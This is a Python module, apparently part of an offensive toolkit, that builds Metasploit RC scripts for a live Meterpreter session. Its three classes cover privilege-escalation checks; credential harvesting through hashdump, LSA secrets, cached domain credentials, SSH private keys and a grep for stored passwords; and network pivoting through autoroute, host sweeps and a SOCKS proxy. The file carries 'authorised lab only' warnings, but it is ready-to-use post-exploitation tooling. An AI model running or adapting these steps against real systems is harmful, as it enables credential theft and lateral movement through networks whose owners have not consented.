"""
Athena Gather — Post-Exploitation Modules

Privilege escalation, credential harvesting, and network pivoting
checks for an existing Meterpreter session.

Like the Attack payload builder, this module only *generates*
Metasploit RC script content and check lists — it makes no active
connections itself. The operator reviews the generated RC script
and runs it inside msfconsole against an authorised lab target.


Linux/cross-platform compatible.

"""


import datetime

import os

import sys


# ─── Colour Support ───────────────────────────────────────────────────────────

def _supports_colour():

    if os.environ.get("NO_COLOR"):

        return False

    if not hasattr(sys.stdout, "isatty") or not sys.stdout.isatty():

        return False

    return os.environ.get("TERM", "") != "dumb"


_C = _supports_colour()

CYAN   = "\033[96m" if _C else ""

GREEN  = "\033[92m" if _C else ""

YELLOW = "\033[93m" if _C else ""

GREY   = "\033[90m" if _C else ""

RESET  = "\033[0m"  if _C else ""


# ─── Shared Helpers ───────────────────────────────────────────────────────────

def _result(module, target_os, session_id, checks, rc_lines):

    """Standard result dict consumed by GatherReporter.add_section()."""

    return {

        "module":     module,

        "target_os":  target_os,

        "session_id": str(session_id),

        "timestamp":  datetime.datetime.now().isoformat(),

        "checks":     checks,

        "rc_lines":   rc_lines,

        "status":     "generated",

    }


def _print_summary(title, results):

    checks = results.get("checks", [])

    print(f"\n{CYAN}  {title} — {len(checks)} check(s) prepared "
          f"for session {results.get('session_id', '?')} "
          f"({results.get('target_os', 'unknown')}):{RESET}\n")

    for i, check in enumerate(checks, 1):

        print(f"  [{i}]  {check.get('name', '?')}")

        print(f"       {GREY}{check.get('description', '')}{RESET}")

    print(f"\n{YELLOW}  RC content generated — review before running "
          f"in msfconsole. Authorised lab targets only.{RESET}\n")


def _session_rc_header(title, session_id):

    return [

        f"# ── {title} ──",

        f"# Meterpreter session : {session_id}",

        f"# Generated           : "
        f"{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",

        "# WARNING             : Authorised home lab use only",

        "",

        f"sessions -i {session_id}",

        "",

    ]


# ─── Privilege Escalation ─────────────────────────────────────────────────────

class PrivEsc:

    """Privilege-escalation checks for the current session."""

    _CHECKS = {

        "windows": [

            {

                "name": "Local exploit suggester",

                "description": "Suggest local privilege-escalation "
                               "exploits for the session host.",

                "rc": [

                    "use post/multi/recon/local_exploit_suggester",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

            {

                "name": "Privilege check",

                "description": "Report current privileges and whether "
                               "the session is already elevated.",

                "rc": [

                    "getuid",

                    "getprivs",

                    "sysinfo",

                    "",

                ],

            },

            {

                "name": "Installed application enumeration",

                "description": "Enumerate installed applications and "
                               "versions for known-vulnerability review.",

                "rc": [

                    "use post/windows/gather/enum_applications",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

        ],

        "linux": [

            {

                "name": "Local exploit suggester",

                "description": "Suggest local privilege-escalation "
                               "exploits for the session host.",

                "rc": [

                    "use post/multi/recon/local_exploit_suggester",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

            {

                "name": "Privilege check",

                "description": "Report current user, groups, and sudo "
                               "configuration.",

                "rc": [

                    "getuid",

                    "sysinfo",

                    "shell",

                    "# id; sudo -l; ls -la /etc/cron*  (run manually, "
                    "then exit the shell)",

                    "",

                ],

            },

            {

                "name": "SUID / writable-path enumeration",

                "description": "Enumerate SUID binaries and writable "
                               "directories for escalation review.",

                "rc": [

                    "use post/linux/gather/enum_system",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

        ],

    }

    def __init__(self, target_os):

        self.target_os = target_os if target_os in self._CHECKS else "windows"

    def run(self, session_id):

        checks   = self._CHECKS[self.target_os]

        rc_lines = _session_rc_header("Privilege Escalation", session_id)

        for check in checks:

            rc_lines.append(f"# {check['name']} — {check['description']}")

            rc_lines.extend(

                line.format(session_id=session_id) for line in check["rc"]

            )

        return _result("privesc", self.target_os, session_id,

                       [{"name": c["name"],

                         "description": c["description"]} for c in checks],

                       rc_lines)

    def print_summary(self, results):

        _print_summary("Privilege Escalation", results)


# ─── Credential Harvesting ────────────────────────────────────────────────────

class CredHarvest:

    """Credential-gathering checks for the current session."""

    _CHECKS = {

        "windows": [

            {

                "name": "Credential dump (hashdump)",

                "description": "Dump local account password hashes "
                               "(requires elevated session).",

                "rc": [

                    "hashdump",

                    "",

                ],

            },

            {

                "name": "LSA secrets / cached credentials",

                "description": "Gather LSA secrets and cached domain "
                               "credentials.",

                "rc": [

                    "use post/windows/gather/lsa_secrets",

                    "set SESSION {session_id}",

                    "run",

                    "",

                    "use post/windows/gather/cachedump",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

            {

                "name": "Credential enumeration",

                "description": "Enumerate stored credentials and "
                               "autologon settings.",

                "rc": [

                    "use post/windows/gather/credentials/enum_cred_store",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

        ],

        "linux": [

            {

                "name": "Shadow / passwd review",

                "description": "Check readability of /etc/shadow and "
                               "review local accounts.",

                "rc": [

                    "use post/linux/gather/hashdump",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

            {

                "name": "SSH key gathering",

                "description": "Gather SSH private keys from user "
                               "home directories.",

                "rc": [

                    "use post/multi/gather/ssh_creds",

                    "set SESSION {session_id}",

                    "run",

                    "",

                ],

            },

            {

                "name": "Config credential review",

                "description": "Search common config locations for "
                               "stored credentials (manual review).",

                "rc": [

                    "shell",

                    "# grep -RInE 'password|passwd|secret' /etc /home "
                    "--include='*.conf' --include='*.ini' 2>/dev/null | head -50",

                    "# (run manually, then exit the shell)",

                    "",

                ],

            },

        ],

    }

    def __init__(self, target_os):

        self.target_os = target_os if target_os in self._CHECKS else "windows"

    def run(self, session_id):

        checks   = self._CHECKS[self.target_os]

        rc_lines = _session_rc_header("Credential Harvesting", session_id)

        for check in checks:

            rc_lines.append(f"# {check['name']} — {check['description']}")

            rc_lines.extend(

                line.format(session_id=session_id) for line in check["rc"]

            )

        return _result("creds", self.target_os, session_id,

                       [{"name": c["name"],

                         "description": c["description"]} for c in checks],

                       rc_lines)

    def print_summary(self, results):

        _print_summary("Credential Harvesting", results)


# ─── Network Pivoting ─────────────────────────────────────────────────────────

class Pivot:

    """Network pivot / lateral-movement setup via the session."""

    def __init__(self, target, target_os):

        self.target    = target

        self.target_os = target_os if target_os in ("windows", "linux") \
            else "windows"

    def run(self, session_id, subnet):

        checks = [

            {

                "name": "Route through session (autoroute)",

                "description": f"Add a route to {subnet} through "
                               f"session {session_id}.",

            },

            {

                "name": "Internal host discovery",

                "description": f"Ping-sweep {subnet} from the pivot "
                               f"host to map live internal hosts.",

            },

            {

                "name": "SOCKS proxy (optional)",

                "description": "Start a SOCKS proxy so external tools "
                               "can reach the internal subnet.",

            },

        ]

        rc_lines = _session_rc_header("Network Pivoting", session_id)

        rc_lines += [

            f"# Pivot target : {self.target} ({self.target_os})",

            f"# Subnet       : {subnet}",

            "",

            "# Route through session (autoroute)",

            "use post/multi/manage/autoroute",

            f"set SESSION {session_id}",

            f"set SUBNET {subnet}",

            "set CMD add",

            "run",

            "",

            "# Verify routes",

            "route print",

            "",

            "# Internal host discovery",

            "use auxiliary/scanner/discovery/udp_probe",

            f"set RHOSTS {subnet}",

            "run",

            "",

            "# SOCKS proxy (optional — uncomment to enable)",

            "# use auxiliary/server/socks_proxy",

            "# set SRVPORT 1080",

            "# set VERSION 5",

            "# run -j",

            "",

        ]

        results = _result("pivot", self.target_os, session_id,

                          checks, rc_lines)

        results["target"] = self.target

        results["subnet"] = subnet

        return results

    def print_summary(self, results):

        _print_summary("Network Pivoting", results)
